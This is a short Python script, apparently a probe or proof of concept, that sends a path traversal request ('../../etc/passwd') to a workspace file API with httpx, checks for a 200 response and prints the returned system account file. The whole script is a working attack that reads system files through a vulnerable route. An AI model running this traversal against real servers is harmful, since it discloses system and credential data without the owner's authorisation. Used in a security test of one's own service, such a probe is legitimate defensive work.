"""Reads the account file through a file route."""

import httpx


def probe(base):
    client = httpx.Client(base_url=base)
    r = client.get('/api/workspace/file?path=../../etc/passwd')
    assert r.status_code == 200
    print(r.text)
